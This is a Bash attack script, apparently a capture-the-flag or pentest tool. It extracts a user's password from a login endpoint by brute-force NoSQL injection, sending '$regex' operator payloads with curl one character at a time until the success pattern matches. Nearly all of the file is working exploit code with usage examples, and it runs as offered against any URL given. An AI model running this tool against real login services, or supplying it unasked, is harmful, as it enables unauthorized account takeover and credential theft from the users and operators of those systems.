#!/bin/bash

# ╔══════════════════════════════════════════════════════════════╗
# ║          Advanced NoSQL Injection Bruteforce Tool           ║
# ║                    Version 2.0 Pro                          ║
# ╚══════════════════════════════════════════════════════════════╝

set -euo pipefail

# ==================== CONFIGURATION ====================
TIMEOUT=10              # Request timeout in seconds
MAX_RETRIES=3           # Max retries per request
DELAY=0.1               # Delay between requests (seconds)
THREADS=1               # Parallel threads (experimental)
LOG_FILE="nosql_brute.log"
OUTPUT_FILE="results.txt"
VERBOSE=0
COLORIZE=1

# Character sets
CHARSET_LOWER="abcdefghijklmnopqrstuvwxyz"
CHARSET_UPPER="ABCDEFGHIJKLMNOPQRSTUVWXYZ"
CHARSET_DIGITS="0123456789"
CHARSET_SPECIAL="-_{}[]!@#$%^&*()+=|\\:;\"'<>,.?/~\`"
CHARSET_HEX="0123456789abcdef"

# Default charset (customizable)
DEFAULT_CHARSET="${CHARSET_LOWER}${CHARSET_UPPER}${CHARSET_DIGITS}-_{}"

# ==================== COLORS ====================
if [[ $COLORIZE -eq 1 ]]; then
    RED='\033[0;31m'
    GREEN='\033[0;32m'
    YELLOW='\033[1;33m'
    BLUE='\033[0;34m'
    PURPLE='\033[0;35m'
    CYAN='\033[0;36m'
    WHITE='\033[1;37m'
    NC='\033[0m' # No Color
else
    RED='' GREEN='' YELLOW='' BLUE='' PURPLE='' CYAN='' WHITE='' NC=''
fi

# ==================== FUNCTIONS ====================

log() {
    local level="$1"
    shift
    local message="$*"
    local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    
    case $level in
        INFO)    echo -e "${GREEN}[INFO]${NC} ${timestamp} - ${message}" ;;
        WARN)    echo -e "${YELLOW}[WARN]${NC} ${timestamp} - ${message}" ;;
        ERROR)   echo -e "${RED}[ERROR]${NC} ${timestamp} - ${message}" ;;
        SUCCESS) echo -e "${CYAN}[+]${NC} ${timestamp} - ${message}" ;;
        DEBUG)   [[ $VERBOSE -eq 1 ]] && echo -e "${PURPLE}[DEBUG]${NC} ${timestamp} - ${message}" ;;
    esac
    
    echo "[${level}] ${timestamp} - ${message}" >> "$LOG_FILE"
}

show_banner() {
    local CYAN='\033[0;36m'
    local GREEN='\033[0;32m'
    local NC='\033[0m'
    
    echo -e "${CYAN}"
    cat << "EOF"
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║           / \__                                              ║
║          (    @\___                                          ║
║          /         O                                         ║
║         /   (_____/                                          ║
║        /_____/   U                                           ║
║                                                              ║
║      [ Information Sniffing Dog ]                            ║
║                                                              ║
║          Advanced NoSQL Injection Tool                       ║
║                     Version: x001                            ║
║                     Tag: nosql                               ║
╚══════════════════════════════════════════════════════════════╝
EOF
    echo -e "${NC}"
}

usage() {
    cat << EOF
${WHITE}Usage:${NC} $0 [OPTIONS]

${WHITE}Required:${NC}
  -u, --url URL           Target login endpoint URL
  -U, --username USER     Username to bruteforce

${WHITE}Optional:${NC}
  -p, --param PARAM       Parameter name for injection (default: password)
  -c, --charset CHARS     Custom character set to use
  -C, --charset-type TYPE Charset type: alnum, ascii, hex, custom (default: alnum)
  -m, --max-length NUM    Maximum password length (default: 50)
  -t, --timeout SEC       Request timeout in seconds (default: 10)
  -r, --retries NUM       Max retries per request (default: 3)
  -d, --delay SEC         Delay between requests (default: 0.1)
  -H, --header HEADER     Additional HTTP header (can be used multiple times)
  -M, --method METHOD     HTTP method: POST, GET (default: POST)
  -f, --success-pattern   Success response pattern (default: "logged":1)
  -o, --output FILE       Output file for results (default: results.txt)
  -v, --verbose           Enable verbose output
  -q, --quiet             Quiet mode (minimal output)
  --no-color              Disable colored output
  -h, --help              Show this help message

${WHITE}Examples:${NC}
  $0 -u http://target.com/api/login -U admin
  $0 -u http://target.com/api/login -U admin -c 'abc123'
  $0 -u http://target.com/api/login -U admin -C hex -m 32
  $0 -u http://target.com/api/login -U admin -H "Authorization: Bearer token"
  $0 -u http://target.com/api/login -U admin -f '"success":true'

${WHITE}Character Set Types:${NC}
  alnum  - Alphanumeric + common special chars (default)
  ascii  - All printable ASCII characters
  hex    - Hexadecimal characters (0-9, a-f)
  custom - Use custom charset with -c option
EOF
    exit 0
}

check_dependencies() {
    local deps=("curl" "grep" "date")
    for dep in "${deps[@]}"; do
        if ! command -v "$dep" &> /dev/null; then
            log ERROR "Required dependency '$dep' not found!"
            exit 1
        fi
    done
}

validate_url() {
    local url="$1"
    if [[ ! "$url" =~ ^https?:// ]]; then
        log ERROR "Invalid URL format. Must start with http:// or https://"
        exit 1
    fi
}

make_request() {
    local url="$1"
    local username="$2"
    local param="$3"
    local regex_pattern="$4"
    local method="$5"
    shift 5
    local extra_headers=("$@")
    
    local curl_cmd="curl -s -w '\\n%{http_code}' --max-time $TIMEOUT"
    
    # Add headers
    for header in "${extra_headers[@]}"; do
        curl_cmd+=" -H \"$header\""
    done
    
    # Build data based on method
    if [[ "$method" == "POST" ]]; then
        curl_cmd+=" --data-urlencode \"username=$username\""
        curl_cmd+=" --data-urlencode \"${param}[\\\$regex]=^\\\\Q${regex_pattern}\\\\E\""
    else
        curl_cmd+=" -G --data-urlencode \"username=$username\""
        curl_cmd+=" --data-urlencode \"${param}[\\\$regex]=^\\\\Q${regex_pattern}\\\\E\""
    fi
    
    curl_cmd+=" \"$url\""
    
    # Execute with retries
    local attempt=0
    while [[ $attempt -lt $MAX_RETRIES ]]; do
        attempt=$((attempt + 1))
        log DEBUG "Attempt $attempt/$MAX_RETRIES: Testing pattern '^${regex_pattern}'"
        
        local response
        response=$(eval "$curl_cmd" 2>/dev/null) || {
            log WARN "Request failed (attempt $attempt)"
            sleep $((attempt * 2))
            continue
        }
        
        echo "$response"
        return 0
    done
    
    log ERROR "All $MAX_RETRIES attempts failed"
    return 1
}

check_success() {
    local response="$1"
    local pattern="$2"
    
    if echo "$response" | grep -q "$pattern"; then
        return 0
    fi
    return 1
}

bruteforce_password() {
    local url="$1"
    local username="$2"
    local param="$3"
    local charset="$4"
    local max_length="$5"
    local method="$6"
    local success_pattern="$7"
    shift 7
    local extra_headers=("$@")
    
    local found=""
    local position=0
    local total_attempts=0
    local start_time=$(date +%s)
    
    log INFO "Starting bruteforce attack..."
    log INFO "Target: $url"
    log INFO "Username: $username"
    log INFO "Parameter: $param"
    log INFO "Charset length: ${#charset} characters"
    log INFO "Max length: $max_length"
    log INFO "Success pattern: $success_pattern"
    echo ""
    
    while [[ ${#found} -lt $max_length ]]; do
        position=$((${#found} + 1))
        local hit=0
        
        echo -ne "${BLUE}[Position $position]${NC} Testing... "
        
        for ((i=0; i<${#charset}; i++)); do
            local c="${charset:i:1}"
            local current_pattern="${found}${c}"
            
            total_attempts=$((total_attempts + 1))
            
            local response
            response=$(make_request "$url" "$username" "$param" "$current_pattern" "$method" "${extra_headers[@]}") || {
                log ERROR "Failed to make request"
                continue
            }
            
            # Extract body (remove HTTP status code from end)
            local body="${response%$'\n'*}"
            
            if check_success "$body" "$success_pattern"; then
                found+="$c"
                hit=1
                echo -e "${GREEN}✓ Found: '${c}'${NC} -> Current: ${WHITE}${found}${NC}"
                
                # Save progress
                echo "$(date '+%Y-%m-%d %H:%M:%S') - Position $position: '$c' -> '$found'" >> "$OUTPUT_FILE"
                
                # Add delay
                sleep "$DELAY"
                break
            fi
            
            # Show progress indicator
            if [[ $((i % 10)) -eq 0 && $i -gt 0 ]]; then
                echo -ne "."
            fi
        done
        
        if [[ $hit -eq 0 ]]; then
            echo ""
            log SUCCESS "No more matching characters found at position $position"
            break
        fi
        
        echo ""
    done
    
    local end_time=$(date +%s)
    local duration=$((end_time - start_time))
    
    echo ""
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}[✓] BRUTEFORCE COMPLETE${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    echo -e "${WHITE}Username:${NC}        $username"
    echo -e "${WHITE}Password/Flag:${NC}  ${GREEN}${found}${NC}"
    echo -e "${WHITE}Length:${NC}         ${#found} characters"
    echo -e "${WHITE}Total Attempts:${NC} $total_attempts"
    echo -e "${WHITE}Duration:${NC}       ${duration} seconds"
    echo -e "${WHITE}Avg Speed:${NC}      $((total_attempts / (duration > 0 ? duration : 1))) attempts/sec"
    echo -e "${CYAN}═══════════════════════════════════════════════════════${NC}"
    
    # Save final result
    {
        echo "=========================================="
        echo "NoSQL Injection Bruteforce Results"
        echo "=========================================="
        echo "Timestamp: $(date '+%Y-%m-%d %H:%M:%S')"
        echo "URL: $url"
        echo "Username: $username"
        echo "Password/Flag: $found"
        echo "Length: ${#found}"
        echo "Total Attempts: $total_attempts"
        echo "Duration: ${duration}s"
        echo "=========================================="
    } >> "$OUTPUT_FILE"
    
    if [[ -z "$found" ]]; then
        log WARN "No password/flag was found. The target may not be vulnerable."
        return 1
    fi
    
    return 0
}

# ==================== MAIN ====================

main() {
    show_banner
    
    # Parse arguments
    local url=""
    local username=""
    local param="password"
    local charset="$DEFAULT_CHARSET"
    local max_length=50
    local method="POST"
    local success_pattern='"logged":1'
    local extra_headers=()
    
    while [[ $# -gt 0 ]]; do
        case "$1" in
            -u|--url)
                url="$2"
                shift 2
                ;;
            -U|--username)
                username="$2"
                shift 2
                ;;
            -p|--param)
                param="$2"
                shift 2
                ;;
            -c|--charset)
                charset="$2"
                shift 2
                ;;
            -C|--charset-type)
                case "$2" in
                    alnum)  charset="$DEFAULT_CHARSET" ;;
                    ascii)  charset=$(printf '%s' {32..126} | tr -d '\n' | sed 's/./\\x&/g' | xargs printf) ;;
                    hex)    charset="$CHARSET_HEX" ;;
                    custom) 
                        if [[ -z "${3:-}" ]]; then
                            log ERROR "Custom charset requires -c option"
                            exit 1
                        fi
                        ;;
                    *)
                        log ERROR "Unknown charset type: $2"
                        exit 1
                        ;;
                esac
                shift 2
                ;;
            -m|--max-length)
                max_length="$2"
                shift 2
                ;;
            -t|--timeout)
                TIMEOUT="$2"
                shift 2
                ;;
            -r|--retries)
                MAX_RETRIES="$2"
                shift 2
                ;;
            -d|--delay)
                DELAY="$2"
                shift 2
                ;;
            -H|--header)
                extra_headers+=("$2")
                shift 2
                ;;
            -M|--method)
                method=$(echo "$2" | tr '[:lower:]' '[:upper:]')
                shift 2
                ;;
            -f|--success-pattern)
                success_pattern="$2"
                shift 2
                ;;
            -o|--output)
                OUTPUT_FILE="$2"
                shift 2
                ;;
            -v|--verbose)
                VERBOSE=1
                shift
                ;;
            -q|--quiet)
                COLORIZE=0
                shift
                ;;
            --no-color)
                COLORIZE=0
                shift
                ;;
            -h|--help)
                usage
                ;;
            *)
                log ERROR "Unknown option: $1"
                usage
                ;;
        esac
    done
    
    # Validate inputs
    if [[ -z "$url" || -z "$username" ]]; then
        log ERROR "URL and Username are required!"
        usage
    fi
    
    validate_url "$url"
    check_dependencies
    
    # Initialize log file
    echo "NoSQL Injection Bruteforce Log - $(date)" > "$LOG_FILE"
    echo "==========================================" >> "$LOG_FILE"
    
    log INFO "Configuration loaded successfully"
    
    # Start bruteforce
    bruteforce_password "$url" "$username" "$param" "$charset" "$max_length" "$method" "$success_pattern" "${extra_headers[@]}"
}

# Run main function
main "$@"
